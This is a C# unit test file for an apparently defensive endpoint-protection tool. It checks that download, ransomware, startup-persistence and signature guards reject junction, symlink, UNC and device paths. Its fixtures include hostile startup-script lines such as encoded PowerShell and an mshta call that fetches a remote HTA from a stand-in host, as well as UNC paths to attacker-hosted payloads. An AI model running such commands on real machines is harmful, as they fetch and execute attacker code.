// SPDX-License-Identifier: GPL-3.0-or-later
using System.Diagnostics;
using System.IO;
using System.Text;
using LockTier.Core.RuntimeGuards;
using LockTier.Presentation;
using Xunit;

namespace LockTier.Presentation.Tests;

public sealed class Wave2RuntimeGuardsHardeningTests : IDisposable
{
    private readonly string _root = Path.Combine(Path.GetTempPath(), "locktier-wave2-rg-" + Guid.NewGuid().ToString("N"));

    public Wave2RuntimeGuardsHardeningTests()
    {
        Directory.CreateDirectory(_root);
    }

    public void Dispose()
    {
        try
        {
            if (Directory.Exists(_root))
            {
                // Remove any junctions/symlinks first so recursive delete never traverses outside _root.
                foreach (var dir in Directory.GetDirectories(_root, "*", SearchOption.AllDirectories))
                {
                    if ((File.GetAttributes(dir) & FileAttributes.ReparsePoint) != 0)
                    {
                        Directory.Delete(dir, recursive: false);
                    }
                }

                Directory.Delete(_root, recursive: true);
            }
        }
        catch
        {
        }
    }

    [Fact]
    public async Task DownloadsThreatWatcher_rejects_files_under_reparse_point_ancestor_directory()
    {
        var realDir = Path.Combine(_root, "real-downloads");
        var linkDir = Path.Combine(_root, "linked-downloads");
        Directory.CreateDirectory(realDir);

        var realFile = Path.Combine(realDir, "sample.exe");
        await File.WriteAllBytesAsync(realFile, Encoding.UTF8.GetBytes("MZ-test-binary-payload"));

        if (!TryCreateDirectoryLink(linkDir, realDir))
        {
            return;
        }

        var viaLink = Path.Combine(linkDir, "sample.exe");

        // Real regular file hashes cleanly.
        var realHash = await DownloadsThreatWatcher.ComputeSha256Async(realFile);
        Assert.NotNull(realHash);
        Assert.Equal(64, realHash!.Length);

        // Full-path reparse ancestor MUST be rejected (no symlink hash oracle).
        Assert.False(DownloadsThreatWatcher.IsWatchedFile(viaLink));
        var linkHash = await DownloadsThreatWatcher.ComputeSha256Async(viaLink);
        Assert.Null(linkHash);
    }

    [Fact]
    public void AntiRansomwareWatcher_rejects_reparse_ancestor_and_offline_files()
    {
        var realDir = Path.Combine(_root, "real-docs");
        var linkDir = Path.Combine(_root, "linked-docs");
        Directory.CreateDirectory(realDir);

        var realFile = Path.Combine(realDir, "report.txt");
        File.WriteAllText(realFile, new string('A', 256));

        Assert.True(AntiRansomwareWatcher.TrySampleFileEntropyForContainment(realFile, out _));

        // Reparse ancestor must be skipped.
        if (TryCreateDirectoryLink(linkDir, realDir))
        {
            var viaLink = Path.Combine(linkDir, "report.txt");
            Assert.False(AntiRansomwareWatcher.TrySampleFileEntropyForContainment(viaLink, out _));
        }

        // Offline attribute must be skipped on Windows.
        if (OperatingSystem.IsWindows())
        {
            var offlineFile = Path.Combine(realDir, "offline.txt");
            File.WriteAllText(offlineFile, new string('B', 256));
            File.SetAttributes(offlineFile, File.GetAttributes(offlineFile) | FileAttributes.Offline);
            try
            {
                Assert.False(AntiRansomwareWatcher.TrySampleFileEntropyForContainment(offlineFile, out _));
            }
            finally
            {
                File.SetAttributes(offlineFile, FileAttributes.Normal);
            }
        }
    }

    [Fact]
    public void PersistenceAndHostsGuard_skips_reparse_startup_dir_and_parses_bplist_in_process()
    {
        var realStartup = Path.Combine(_root, "real-startup");
        var linkStartup = Path.Combine(_root, "link-startup");
        Directory.CreateDirectory(realStartup);
        File.WriteAllText(Path.Combine(realStartup, "evil.cmd"), "powershell -enc AAAA");

        if (TryCreateDirectoryLink(linkStartup, realStartup))
        {
            var statePath = Path.Combine(_root, "reparse-baseline.json");
            var guard = new PersistenceAndHostsGuard(
                statePath: statePath,
                hostsPath: Path.Combine(_root, "missing-hosts"),
                startupDirs: [linkStartup],
                includeRegistryRunKeys: false);

            Assert.Empty(guard.CheckForChanges());
            // Adding a new file inside the reparse startup dir must still be ignored.
            File.WriteAllText(Path.Combine(realStartup, "evil2.cmd"), "mshta http://evil.example/a.hta");
            Assert.Empty(guard.CheckForChanges());
        }

        // Binary plist parsing must work purely in-process from raw bytes without spawning /usr/bin/plutil.
        var bplist = BuildMinimalBinaryPlist("/tmp/evil-agent", "--daemon");
        var extracted = PersistenceAndHostsGuard.TryExtractBinaryPlistCommand(bplist, "/nonexistent/--evil-flag");
        Assert.Equal("/tmp/evil-agent --daemon", extracted);
    }

    [Fact]
    public void PersistenceAndHostsGuard_InitializedStartupDirs_baselines_newly_added_dir_without_fp_storm()
    {
        var dirA = Path.Combine(_root, "startup-a");
        var dirB = Path.Combine(_root, "startup-b");
        Directory.CreateDirectory(dirA);
        Directory.CreateDirectory(dirB);
        File.WriteAllText(Path.Combine(dirA, "existing-a.cmd"), "@echo off");
        File.WriteAllText(Path.Combine(dirB, "preexisting-b.cmd"), "@echo off");

        var statePath = Path.Combine(_root, "init-dirs-baseline.json");
        var hostsPath = Path.Combine(_root, "missing-hosts");

        // 1. First run baselines dirA only.
        var guard1 = new PersistenceAndHostsGuard(
            statePath: statePath,
            hostsPath: hostsPath,
            startupDirs: [dirA],
            includeRegistryRunKeys: false);
        Assert.Empty(guard1.CheckForChanges());

        // 2. Second run adds dirB (which already contains preexisting-b.cmd) -> MUST capture baseline cleanly (0 findings).
        var guard2 = new PersistenceAndHostsGuard(
            statePath: statePath,
            hostsPath: hostsPath,
            startupDirs: [dirA, dirB],
            includeRegistryRunKeys: false);
        Assert.Empty(guard2.CheckForChanges());

        // 3. Third run adds a new malicious script to dirB -> MUST alert now that dirB is initialized.
        File.WriteAllText(Path.Combine(dirB, "dropped-after-baseline.cmd"), "powershell -enc SQBFAFgA");
        var findings = guard2.CheckForChanges();
        var finding = Assert.Single(findings);
        Assert.Contains("dropped-after-baseline.cmd", finding.Summary, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]
    public void PersistenceAndHostsGuard_expands_user_profile_env_vars_against_target_profile()
    {
        var sep = Path.DirectorySeparatorChar;
        var targetProfile = OperatingSystem.IsWindows() ? @"C:\Users\Alice" : "/home/alice";
        var extractedLocal = PersistenceAndHostsGuard.TryExtractExecutablePath(
            $"%LOCALAPPDATA%{sep}Updater{sep}app.exe --silent",
            targetProfile);
        Assert.Equal(Path.Combine(targetProfile, "AppData", "Local", "Updater", "app.exe"), extractedLocal);

        var extractedRoaming = PersistenceAndHostsGuard.TryExtractExecutablePath(
            $"\"%APPDATA%{sep}Vendor{sep}helper.exe\" /bg",
            targetProfile);
        Assert.Equal(Path.Combine(targetProfile, "AppData", "Roaming", "Vendor", "helper.exe"), extractedRoaming);

        var extractedProfile = PersistenceAndHostsGuard.TryExtractExecutablePath(
            $"%USERPROFILE%{sep}Tools{sep}tool.exe",
            targetProfile);
        Assert.Equal(Path.Combine(targetProfile, "Tools", "tool.exe"), extractedProfile);
    }

    [Theory]
    [InlineData(@"\\attacker.example\share\payload.exe")]
    [InlineData("//attacker.example/share/payload.exe")]
    [InlineData(@"\/attacker.example\share\payload.exe")]
    [InlineData(@"/\attacker.example/share/payload.exe")]
    [InlineData(@"\\?\UNC\attacker.example\share\payload.exe")]
    [InlineData(@"\\?\C:\Windows\System32\cmd.exe")]
    [InlineData(@"\\.\C:\Windows\System32\cmd.exe")]
    [InlineData(@"\??\C:\Windows\System32\cmd.exe")]
    public void BinarySignatureVerifier_rejects_unc_mixed_slash_and_device_paths_before_verifier(string badPath)
    {
        BinarySignatureVerifier.ClearSignatureCacheForTests();
        var verifierInvoked = false;
        BinarySignatureVerifier.MacOsCodesignVerifierForTests = _ =>
        {
            verifierInvoked = true;
            return true;
        };
        try
        {
            Assert.False(BinarySignatureVerifier.HasTrustedAuthenticodeSignature(badPath));
            Assert.False(verifierInvoked);
        }
        finally
        {
            BinarySignatureVerifier.MacOsCodesignVerifierForTests = null;
            BinarySignatureVerifier.ClearSignatureCacheForTests();
        }
    }

    [Fact]
    public void BinarySignatureVerifier_rejects_relative_and_reparse_paths_and_verifies_signed_windows_binary()
    {
        BinarySignatureVerifier.ClearSignatureCacheForTests();
        Assert.False(BinarySignatureVerifier.HasTrustedAuthenticodeSignature(@"relative\foo.exe"));
        Assert.False(BinarySignatureVerifier.HasTrustedAuthenticodeSignature("cmd.exe"));

        if (OperatingSystem.IsWindows())
        {
            var realDir = Path.Combine(_root, "sig-real");
            var linkDir = Path.Combine(_root, "sig-link");
            Directory.CreateDirectory(realDir);
            var cmdExe = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.System), "cmd.exe");
            if (File.Exists(cmdExe))
            {
                // Real signed Windows system binary must still verify cleanly via safe handle.
                Assert.True(BinarySignatureVerifier.HasTrustedAuthenticodeSignature(cmdExe));

                var copiedExe = Path.Combine(realDir, "cmd-copy.exe");
                File.Copy(cmdExe, copiedExe, overwrite: true);
                if (TryCreateDirectoryLink(linkDir, realDir))
                {
                    var viaLink = Path.Combine(linkDir, "cmd-copy.exe");
                    Assert.False(BinarySignatureVerifier.HasTrustedAuthenticodeSignature(viaLink));
                }
            }
        }
    }

    [Fact]
    public async Task RuntimeGuardFileSafety_enforces_expectedRootDir_and_overlapped_async_reads()
    {
        var watchedRoot = Path.Combine(_root, "watched-root");
        var outsideRoot = Path.Combine(_root, "outside-root");
        Directory.CreateDirectory(watchedRoot);
        Directory.CreateDirectory(outsideRoot);

        var insideFile = Path.Combine(watchedRoot, "ok.bin");
        var outsideFile = Path.Combine(outsideRoot, "secret.bin");
        await File.WriteAllBytesAsync(insideFile, Encoding.UTF8.GetBytes("safe-payload-bytes"));
        await File.WriteAllBytesAsync(outsideFile, Encoding.UTF8.GetBytes("outside-secret-bytes"));

        // File strictly under expectedRootDir succeeds for both sync and async (FILE_FLAG_OVERLAPPED) reads.
        using (var syncStream = RuntimeGuardFileSafety.TryOpenSafeReadStream(
                   insideFile,
                   maxBytes: 1024,
                   allowEmpty: false,
                   useAsync: false,
                   expectedRootDir: watchedRoot))
        {
            Assert.NotNull(syncStream);
            Assert.Equal("safe-payload-bytes".Length, syncStream!.Length);
        }

        await using (var asyncStream = RuntimeGuardFileSafety.TryOpenSafeReadStream(
                         insideFile,
                         maxBytes: 1024,
                         allowEmpty: false,
                         useAsync: true,
                         expectedRootDir: watchedRoot))
        {
            Assert.NotNull(asyncStream);
            var buf = new byte[64];
            var read = await asyncStream!.ReadAsync(buf);
            Assert.Equal("safe-payload-bytes", Encoding.UTF8.GetString(buf, 0, read));
        }

        // File outside expectedRootDir is rejected.
        Assert.Null(RuntimeGuardFileSafety.TryOpenSafeReadStream(
            outsideFile,
            maxBytes: 1024,
            allowEmpty: false,
            expectedRootDir: watchedRoot));

        // File reached via directory junction inside watchedRoot pointing outside is rejected.
        var escapeLink = Path.Combine(watchedRoot, "escape-link");
        if (TryCreateDirectoryLink(escapeLink, outsideRoot))
        {
            var viaEscape = Path.Combine(escapeLink, "secret.bin");
            Assert.Null(RuntimeGuardFileSafety.TryOpenSafeReadStream(
                viaEscape,
                maxBytes: 1024,
                allowEmpty: false,
                expectedRootDir: watchedRoot));
        }
    }

    [Fact]
    public void DownloadsThreatWatcher_dispose_disposes_watcher_before_cts_without_throwing_under_events()
    {
        var dlDir = Path.Combine(_root, "dispose-dl");
        Directory.CreateDirectory(dlDir);

        var watcher = new DownloadsThreatWatcher((_, _) => Task.CompletedTask, dlDir);
        Assert.True(watcher.IsWatching);

        // Emit rapid file events right before and during Dispose to verify no ObjectDisposedException.
        for (var i = 0; i < 10; i++)
        {
            File.WriteAllText(Path.Combine(dlDir, $"probe-{i}.txt"), "hello");
        }

        watcher.Dispose();
        watcher.Dispose(); // Idempotent double-dispose must not throw.
    }

    private static bool TryCreateDirectoryLink(string linkPath, string targetPath)
    {
        try
        {
            if (OperatingSystem.IsWindows())
            {
                // Directory junctions do not require administrator privileges on Windows.
                using var proc = Process.Start(new ProcessStartInfo("cmd.exe", $"/c mklink /J \"{linkPath}\" \"{targetPath}\"")
                {
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                });
                if (proc is null) return false;
                proc.WaitForExit(5000);
                return proc.ExitCode == 0 && Directory.Exists(linkPath);
            }

            Directory.CreateSymbolicLink(linkPath, targetPath);
            return Directory.Exists(linkPath);
        }
        catch
        {
            return false;
        }
    }

    private static byte[] BuildMinimalBinaryPlist(string program, string arg)
    {
        // Objects:
        // 0: dict { 1 -> 2 }
        // 1: ASCII string "ProgramArguments"
        // 2: array [ 3, 4 ]
        // 3: ASCII string program
        // 4: ASCII string arg
        using var ms = new MemoryStream();
        ms.Write("bplist00"u8);

        var offsets = new List<int>();

        // Obj 0: dict with 1 pair (key=1, val=2)
        offsets.Add((int)ms.Position);
        ms.WriteByte(0xD1);
        ms.WriteByte(0x01);
        ms.WriteByte(0x02);

        // Obj 1: ASCII string "ProgramArguments" (16 bytes -> 0x5F 0x10 0x10 ...)
        offsets.Add((int)ms.Position);
        var keyBytes = Encoding.ASCII.GetBytes("ProgramArguments");
        ms.WriteByte(0x5F);
        ms.WriteByte(0x10);
        ms.WriteByte((byte)keyBytes.Length);
        ms.Write(keyBytes);

        // Obj 2: array of 2 refs (3, 4)
        offsets.Add((int)ms.Position);
        ms.WriteByte(0xA2);
        ms.WriteByte(0x03);
        ms.WriteByte(0x04);

        // Obj 3: ASCII string program
        offsets.Add((int)ms.Position);
        WriteAsciiStringObject(ms, program);

        // Obj 4: ASCII string arg
        offsets.Add((int)ms.Position);
        WriteAsciiStringObject(ms, arg);

        var offsetTableOffset = (ulong)ms.Position;
        foreach (var off in offsets)
        {
            ms.WriteByte((byte)off);
        }

        // 32-byte trailer
        var trailer = new byte[32];
        trailer[6] = 1; // offsetIntSize
        trailer[7] = 1; // objectRefSize
        WriteBigEndianUInt64(trailer, 8, (ulong)offsets.Count);
        WriteBigEndianUInt64(trailer, 16, 0); // topObject = 0
        WriteBigEndianUInt64(trailer, 24, offsetTableOffset);
        ms.Write(trailer);

        return ms.ToArray();
    }

    private static void WriteAsciiStringObject(MemoryStream ms, string value)
    {
        var bytes = Encoding.ASCII.GetBytes(value);
        if (bytes.Length < 15)
        {
            ms.WriteByte((byte)(0x50 | bytes.Length));
        }
        else
        {
            ms.WriteByte(0x5F);
            ms.WriteByte(0x10);
            ms.WriteByte((byte)bytes.Length);
        }

        ms.Write(bytes);
    }

    private static void WriteBigEndianUInt64(byte[] buf, int offset, ulong val)
    {
        for (var i = 7; i >= 0; i--)
        {
            buf[offset + i] = (byte)(val & 0xFF);
            val >>= 8;
        }
    }
}
